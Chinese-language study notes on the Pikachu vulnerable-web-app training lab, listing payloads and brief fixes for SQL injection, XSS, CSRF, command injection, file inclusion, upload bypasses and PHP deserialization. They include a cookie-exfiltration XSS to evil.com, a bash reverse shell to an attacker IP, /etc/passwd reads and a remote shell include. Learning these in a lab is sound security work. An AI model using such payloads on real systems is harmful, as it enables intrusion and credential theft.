# Pikachu 漏洞学习笔记

## 环境搭建

```bash
# 在Termux中启动Pikachu
cd /path/to/pikachu
php -S 0.0.0.0:8080

# 访问
http://localhost:8080/pikachu
```

---

## SQL注入

### 数字型注入

**Payload**:
```
http://pikachu/vul/sqli/sqli_num.php?id=1 or 1=1
http://pikachu/vul/sqli/sqli_num.php?id=1 and 1=2
```

**获取数据库信息**:
```
http://pikachu/vul/sqli/sqli_num.php?id=1 union select 1,version(),3
```

**修复**: 使用参数化查询

---

### 字符型注入

**Payload**:
```
http://pikachu/vul/sqli/sqli_str.php?name=admin' or 1=1--
http://pikachu/vul/sqli/sqli_str.php?name=admin' and 1=2--
```

**获取表名**:
```
http://pikachu/vul/sqli/sqli_str.php?name=admin' union select 1,group_concat(table_name),3 from information_schema.tables where table_schema=database()--
```

**修复**: 使用参数化查询

---

### 搜索型注入

**Payload**:
```
http://pikachu/vul/sqli/sqli_search.php?keyword=1' or 1=1--
http://pikachu/vul/sqli/sqli_search.php?keyword=1' and 1=2--
```

**修复**: 使用参数化查询

---

### XX型注入

**Payload**:
```
http://pikachu/vul/sqli/sqli_x.php?name=admin') or 1=1--
```

**修复**: 使用参数化查询

---

### 宽字节注入

**原理**: GBK编码下，%df'会被解析为一个汉字

**Payload**:
```
http://pikachu/vul/sqli/sqli_widebyte.php?username=%df' or 1=1--&password=123
```

**修复**: 使用utf8编码，使用参数化查询

---

## XSS

### 反射型XSS(get)

**Payload**:
```
http://pikachu/vul/xss/xss_reflected_get.php?message=<script>alert(1)</script>
```

**绕过方法**:
```html
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<iframe src=javascript:alert(1)>
```

**修复**: HTML实体编码

---

### 反射型XSS(post)

**位置**: 表单提交

**Payload**:
```html
<script>alert(1)</script>
```

**绕过方法**:
```html
<script>confirm(document.cookie)</script>
<script>prompt(document.domain)</script>
```

**修复**: HTML实体编码

---

### 存储型XSS

**位置**: 留言板

**Payload**:
```html
<script>alert(document.cookie)</script>
```

**高级Payload**:
```html
<script>
new Image().src="http://evil.com/log?cookie="+encodeURIComponent(document.cookie);
</script>
```

**修复**: HTML实体编码

---

### DOM型XSS

**Payload**:
```
http://pikachu/vul/xss/xss_dom.php?text=<script>alert(1)</script>
```

**绕过方法**:
```
http://pikachu/vul/xss/xss_dom.php?text=<img%20src=x%20onerror=alert(1)>
```

**修复**: 使用textContent

---

### XSS盲打

**场景**: 后台管理员可见，前端不可见

**Payload**:
```html
<script>new Image().src="http://evil.com/admin_visit"</script>
```

**修复**: HTML实体编码

---

## CSRF

### 普通CSRF

**场景**: 修改密码

**利用方式**:
1. 构造恶意页面
2. 诱使受害者访问
3. 自动提交表单

**恶意页面**:
```html
<html>
<body>
<form action="http://pikachu/vul/csrf/csrf.html" method="POST">
<input type="hidden" name="password_new" value="hacked">
<input type="hidden" name="password_conf" value="hacked">
<input type="hidden" name="submit" value="提交">
</form>
<script>document.forms[0].submit()</script>
</body>
</html>
```

**修复**: 添加CSRF Token

---

### CSRF Token绕过

**场景**: Token在URL中传递

**利用方式**:
1. 获取Token
2. 在URL中传递Token
3. 构造恶意链接

**修复**: Token放在请求体中

---

## 命令执行

### 普通命令执行

**Payload**:
```
127.0.0.1; ls
127.0.0.1 && cat /etc/passwd
```

**获取反弹Shell**:
```
127.0.0.1; bash -i >& /dev/tcp/attacker_ip/port 0>&1
```

**修复**: 使用白名单验证

---

### 命令执行(盲注)

**Payload**:
```
127.0.0.1 && ping -c 1 127.0.0.1
127.0.0.1 && sleep 5
```

**时间盲注**:
```
127.0.0.1 && if [ $(whoami|cut -c1) = 'r' ]; then sleep 5; fi
```

**修复**: 使用白名单验证

---

## 文件包含

### 本地文件包含(LFI)

**Payload**:
```
http://pikachu/vul/fileinclude/fi_local.php?filename=../../etc/passwd
http://pikachu/vul/fileinclude/fi_local.php?filename=../../var/log/apache2/access.log
```

**日志注入**:
```
在User-Agent中输入: <?php phpinfo(); ?>
然后访问: http://pikachu/vul/fileinclude/fi_local.php?filename=../../var/log/apache2/access.log
```

**修复**: 使用白名单验证路径

---

### 远程文件包含(RFI)

**Payload**:
```
http://pikachu/vul/fileinclude/fi_remote.php?filename=http://evil.com/shell.php
```

**修复**: 禁止远程包含

---

## 文件上传

### 普通文件上传

**Payload**:
```
上传 shell.php
内容: <?php phpinfo(); ?>
```

**路径**:
```
http://pikachu/vul/upload/uploads/shell.php
```

**修复**: 验证文件类型和内容

---

### 文件上传(前端验证绕过)

**方法**:
1. 修改文件扩展名
2. 使用Burp Suite拦截修改Content-Type

**操作步骤**:
1. 准备shell.php文件
2. 修改扩展名为shell.jpg
3. 上传时用Burp拦截，改回shell.php
4. 修改Content-Type为image/jpeg

**修复**: 服务端验证

---

### 文件上传(Magic Number绕过)

**原理**: 服务器验证文件头部魔数

**Payload**:
```
GIF89a<?php phpinfo(); ?>
```

**修复**: 验证文件完整内容

---

### 文件上传(.user.ini)

**原理**: PHP会解析.user.ini中的auto_prepend_file

**步骤**:
1. 上传.user.ini文件
```
auto_prepend_file=shell.jpg
```
2. 上传shell.jpg文件
```
<?php phpinfo(); ?>
```
3. 访问任意PHP文件，shell.jpg会被自动包含

**修复**: 禁止上传.user.ini文件

---

## 密码破解

### 简单密码破解

**场景**: 登录页面

**常见密码**:
```
admin/admin
admin/123456
admin/password
root/root
test/test
```

**工具**: Burp Suite Intruder

**修复**: 强密码策略，账号锁定

---

## 越权访问

### 水平越权

**场景**: 用户只能访问自己的信息

**Payload**:
```
http://pikachu/vul/overpermission/op1.php?id=1
修改id参数为其他用户ID
```

**修复**: 验证用户权限

---

### 垂直越权

**场景**: 普通用户访问管理员功能

**Payload**:
```
普通用户登录后访问管理员页面
http://pikachu/vul/overpermission/op2_admin.php
```

**修复**: 基于角色的访问控制

---

## 不安全的反序列化

**原理**: PHP反序列化漏洞

**Payload**:
```php
<?php
class Test {
    public $data = '<?php phpinfo(); ?>';
}
$obj = new Test();
echo base64_encode(serialize($obj));
?>
```

**利用**: 将序列化数据传入反序列化函数

**修复**: 禁止用户控制的反序列化

---

## 安全建议

1. 对所有输入进行验证
2. 使用参数化查询防止SQL注入
3. HTML实体编码防止XSS
4. 添加CSRF Token
5. 使用白名单验证文件上传
6. 禁止文件包含中的路径遍历
7. 使用角色权限控制
8. 禁止用户控制的反序列化